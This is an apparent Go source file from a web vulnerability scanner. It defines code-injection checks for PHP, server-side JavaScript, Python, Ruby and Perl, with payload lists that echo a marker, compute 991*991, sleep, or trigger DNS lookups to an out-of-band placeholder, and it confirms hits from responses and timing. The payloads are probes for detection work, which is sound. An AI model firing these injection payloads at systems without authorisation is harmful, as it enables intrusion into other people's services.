package activescan

import (
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/vexar/vexar/internal/intruder"
	"github.com/vexar/vexar/internal/scanner"
)

const (
	codeInjMarker = "vxci_991827"
	codeInjProd   = "982081" // 991 * 991
)

var (
	codeInjContexts = []intruder.PayloadContext{
		intruder.CtxQuery, intruder.CtxForm, intruder.CtxJSON, intruder.CtxXML, intruder.CtxHeader, intruder.CtxPath,
	}
	phpSleepRE  = regexp.MustCompile(`(?:sleep|usleep)\((\d+)\)`)
	ssjsSleepRE = regexp.MustCompile(`(?:Atomics\.wait\([^,]+,0,0,|Date\.now\(\)-d<)(\d+)`)
	pySleepRE   = regexp.MustCompile(`sleep\((\d+)\)`)
	rbSleepRE   = regexp.MustCompile(`sleep\((\d+)\)`)
	plSleepRE   = regexp.MustCompile(`sleep\((\d+)\)`)
	genSleepRE  = regexp.MustCompile(`(?:(?:sleep|usleep)\((\d+)\)|Thread\.sleep\((\d+)\)|Date\.now\(\)-d<(\d+))`)
)

var phpInjectionCheck = Check{
	ID:        "php_injection",
	Title:     "PHP code injection",
	VulnClass: "code-injection",
	Severity:  scanner.High,
	Contexts:  codeInjContexts,
	Groups: []ProbeGroup{
		{Level: 1, Role: "eval", Payloads: []string{
			`';echo 'vxci_'.'991827';//`,
			`";echo 'vxci_'.'991827';//`,
			`${@print('vxci_'.'991827')}`,
			`echo 'vxci_'.'991827';`,
			`991*991`,
		}},
		{Level: 2, Role: "eval", Payloads: []string{
			`'.('vxci_'.'991827').'`,
			`".('vxci_'.'991827')."`,
			`<?php echo 'vxci_'.'991827'; ?>`,
			`<?=991*991?>`,
			`${@print(991*991)}`,
		}},
		{Level: 3, Role: "time", Payloads: []string{
			`';sleep(3);//`,
			`";sleep(3);//`,
			`sleep(3);`,
			`';usleep(3000000);//`,
		}},
		{Level: 3, Role: "blind", Payloads: []string{
			`';gethostbyname('{{OAST}}');//`,
			`";gethostbyname('{{OAST}}');//`,
		}},
	},
	Analyze: func(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
		return analyzeCodeInjection(base, defs, groups, pt, "PHP", phpSleepRE, []string{
			"Parse error: syntax error",
			"Fatal error: Uncaught",
			"eval()'d code",
		})
	},
}

var ssjsInjectionCheck = Check{
	ID:        "ssjs_injection",
	Title:     "Server-side JavaScript code injection",
	VulnClass: "code-injection",
	Severity:  scanner.High,
	Contexts:  codeInjContexts,
	Groups: []ProbeGroup{
		{Level: 1, Role: "eval", Payloads: []string{
			`';return 'vxci_'+'991827';//`,
			`";return 'vxci_'+'991827';//`,
			`'vxci_'+'991827'`,
			`String(991*991)`,
			"`${991*991}`",
		}},
		{Level: 2, Role: "eval", Payloads: []string{
			`'+('vxci_'+'991827')+'`,
			`"+('vxci_'+'991827')+"`,
			`res.end('vxci_'+'991827')`,
			`991*991`,
		}},
		{Level: 3, Role: "time", Payloads: []string{
			`';var d=Date.now();while(Date.now()-d<3000){};//`,
			`";var d=Date.now();while(Date.now()-d<3000){};//`,
			`;Atomics.wait(new Int32Array(new SharedArrayBuffer(4)),0,0,3000);//`,
		}},
		{Level: 3, Role: "blind", Payloads: []string{
			`require('dns').lookup('{{OAST}}',function(){})`,
			`global.process.mainModule.require('dns').lookup('{{OAST}}',function(){})`,
		}},
	},
	Analyze: func(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
		return analyzeCodeInjection(base, defs, groups, pt, "Server-side JavaScript", ssjsSleepRE, []string{
			"evalmachine.<anonymous>",
			"at eval (",
			"at Object.<anonymous>",
			"ReferenceError:",
		})
	},
}

var pythonInjectionCheck = Check{
	ID:        "python_injection",
	Title:     "Python code injection",
	VulnClass: "code-injection",
	Severity:  scanner.High,
	Contexts:  codeInjContexts,
	Groups: []ProbeGroup{
		{Level: 1, Role: "eval", Payloads: []string{
			`'vxci_'+'991827'`,
			`'+('vxci_'+'991827')+'`,
			`"+('vxci_'+'991827')+"`,
			`str(991*991)`,
			`991*991`,
		}},
		{Level: 2, Role: "eval", Payloads: []string{
			`';print('vxci_'+'991827')#`,
			`";print('vxci_'+'991827')#`,
			`__import__('builtins').str(991*991)`,
			`f"{991*991}"`,
		}},
		{Level: 3, Role: "time", Payloads: []string{
			`__import__('time').sleep(3)`,
			`'+str(__import__('time').sleep(3))+'`,
			`"+str(__import__('time').sleep(3))+"`,
			"\n__import__('time').sleep(3)#",
		}},
		{Level: 3, Role: "blind", Payloads: []string{
			`__import__('socket').gethostbyname('{{OAST}}')`,
		}},
	},
	Analyze: func(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
		return analyzeCodeInjection(base, defs, groups, pt, "Python", pySleepRE, []string{
			"Traceback (most recent call last):",
			`File "<string>", line`,
		})
	},
}

var rubyInjectionCheck = Check{
	ID:        "ruby_injection",
	Title:     "Ruby code injection",
	VulnClass: "code-injection",
	Severity:  scanner.High,
	Contexts:  codeInjContexts,
	Groups: []ProbeGroup{
		{Level: 1, Role: "eval", Payloads: []string{
			`'vxci_'+'991827'`,
			`"#{'vxci_'+'991827'}"`,
			`'+('vxci_'+'991827')+'`,
			`"+('vxci_'+'991827')+"`,
			`#{991*991}`,
		}},
		{Level: 2, Role: "eval", Payloads: []string{
			`;puts('vxci_'+'991827');#`,
			`';puts('vxci_'+'991827');#`,
			`(991*991).to_s`,
		}},
		{Level: 3, Role: "time", Payloads: []string{
			`sleep(3)`,
			`';sleep(3);#`,
			`";sleep(3);#`,
		}},
		{Level: 3, Role: "blind", Payloads: []string{
			`require('resolv');Resolv.getaddress('{{OAST}}')`,
		}},
	},
	Analyze: func(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
		return analyzeCodeInjection(base, defs, groups, pt, "Ruby", rbSleepRE, []string{
			"SyntaxError: (eval):",
			"NameError: undefined local variable",
			"NoMethodError: undefined method",
		})
	},
}

var perlInjectionCheck = Check{
	ID:        "perl_injection",
	Title:     "Perl code injection",
	VulnClass: "code-injection",
	Severity:  scanner.High,
	Contexts:  codeInjContexts,
	Groups: []ProbeGroup{
		{Level: 1, Role: "eval", Payloads: []string{
			`'vxci_'.'991827'`,
			`'.('vxci_'.'991827').'`,
			`".('vxci_'.'991827')."`,
			`@{[991*991]}`,
		}},
		{Level: 2, Role: "eval", Payloads: []string{
			`;print 'vxci_'.'991827';#`,
			`';print 'vxci_'.'991827';#`,
		}},
		{Level: 3, Role: "time", Payloads: []string{
			`sleep(3)`,
			`';sleep(3);#`,
			`";sleep(3);#`,
		}},
		{Level: 3, Role: "blind", Payloads: []string{
			`use Socket;inet_aton('{{OAST}}')`,
		}},
	},
	Analyze: func(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
		return analyzeCodeInjection(base, defs, groups, pt, "Perl", plSleepRE, []string{
			"syntax error at (eval",
			"Bareword found where operator expected at (eval",
		})
	},
}

var genericCodeInjectionCheck = Check{
	ID:        "code_injection_generic",
	Title:     "Unidentified code injection",
	VulnClass: "code-injection",
	Severity:  scanner.High,
	Contexts:  codeInjContexts,
	Groups: []ProbeGroup{
		{Level: 2, Role: "eval", Payloads: []string{
			`;991*991;`,
			`';991*991;'`,
			`";991*991;"`,
		}},
		{Level: 3, Role: "time", Payloads: []string{
			`';sleep(3);//`,
			`";sleep(3);//`,
			`'+str(__import__('time').sleep(3))+'`,
			`';var d=Date.now();while(Date.now()-d<3000){};//`,
			`${T(java.lang.Thread).sleep(3000)}`,
		}},
	},
	Analyze: func(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
		return analyzeCodeInjection(base, defs, groups, pt, "Code", genSleepRE, nil)
	},
}

func analyzeCodeInjection(base *ProbeResult, defs []ProbeGroup, groups [][]*ProbeResult, pt InsertionPoint, lang string, sleepRE *regexp.Regexp, errorHints []string) *Analysis {
	baseBody := bodyOf(base)

	for g, grp := range defs {
		if grp.Role != "eval" || g >= len(groups) {
			continue
		}
		for i, r := range groups[g] {
			if r == nil || r.Err != "" || r.Flow == nil {
				continue
			}
			body := bodyOf(r)
			if !strings.Contains(r.Payload, codeInjMarker) && !strings.Contains(baseBody, codeInjMarker) && strings.Contains(body, codeInjMarker) {
				return &Analysis{
					Found:      true,
					Confidence: "certain",
					Evidence:   flatIndex(groups, g, i),
					Detail:     lang + " code injection at " + pt.Location + " parameter '" + pt.Name + "': payload " + strconv.Quote(r.Payload) + " evaluated to marker " + codeInjMarker + ".",
				}
			}
			if strings.Contains(r.Payload, "991*991") && !productPresent(baseBody, codeInjProd) && productPresent(body, codeInjProd) {
				return &Analysis{
					Found:      true,
					Confidence: "certain",
					Evidence:   flatIndex(groups, g, i),
					Detail:     lang + " code injection at " + pt.Location + " parameter '" + pt.Name + "': arithmetic payload " + strconv.Quote(r.Payload) + " evaluated to " + codeInjProd + ".",
				}
			}
		}
	}

	if len(errorHints) > 0 {
		for g, grp := range defs {
			if grp.Role != "eval" || g >= len(groups) {
				continue
			}
			for i, r := range groups[g] {
				if r == nil || r.Err != "" || r.Flow == nil {
					continue
				}
				body := bodyOf(r)
				for _, hint := range errorHints {
					if !strings.Contains(baseBody, hint) && strings.Contains(body, hint) {
						return &Analysis{
							Found:      true,
							Confidence: "firm",
							Evidence:   flatIndex(groups, g, i),
							Detail:     lang + " syntax/eval error differential at " + pt.Location + " parameter '" + pt.Name + "': probe " + strconv.Quote(r.Payload) + " triggered " + strconv.Quote(hint) + ".",
						}
					}
				}
			}
		}
	}

	if sleepRE != nil {
		for g, grp := range defs {
			if grp.Role != "time" || g >= len(groups) {
				continue
			}
			for i, r := range groups[g] {
				if r == nil || r.Err != "" {
					continue
				}
				secs := extractSleepSeconds(sleepRE, r.Payload)
				if secs <= 0 {
					continue
				}
				if timingConfirmed(base, r, secs) {
					return &Analysis{
						Found:      true,
						Confidence: "firm",
						Evidence:   flatIndex(groups, g, i),
						Detail:     "Time-based " + lang + " code injection at " + pt.Location + " parameter '" + pt.Name + "': probe " + strconv.Quote(r.Payload) + " delayed the response to " + r.Duration.String() + ".",
					}
				}
			}
		}
	}
	return nil
}

func extractSleepSeconds(re *regexp.Regexp, payload string) int {
	m := re.FindStringSubmatch(payload)
	if m == nil {
		return 0
	}
	for _, g := range m[1:] {
		if g == "" {
			continue
		}
		n, err := strconv.Atoi(g)
		if err != nil || n <= 0 {
			continue
		}
		if n >= 1000000 {
			return n / 1000000
		}
		if n >= 1000 {
			return n / 1000
		}
		return n
	}
	return 0
}

func timingConfirmed(base, probe *ProbeResult, secs int) bool {
	if probe == nil || secs <= 0 {
		return false
	}
	want := time.Duration(secs) * time.Second
	if probe.Duration < want-300*time.Millisecond {
		return false
	}
	if base != nil {
		if base.Duration >= want-1500*time.Millisecond {
			return false
		}
		if probe.Duration < base.Duration+want-500*time.Millisecond {
			return false
		}
	}
	return true
}
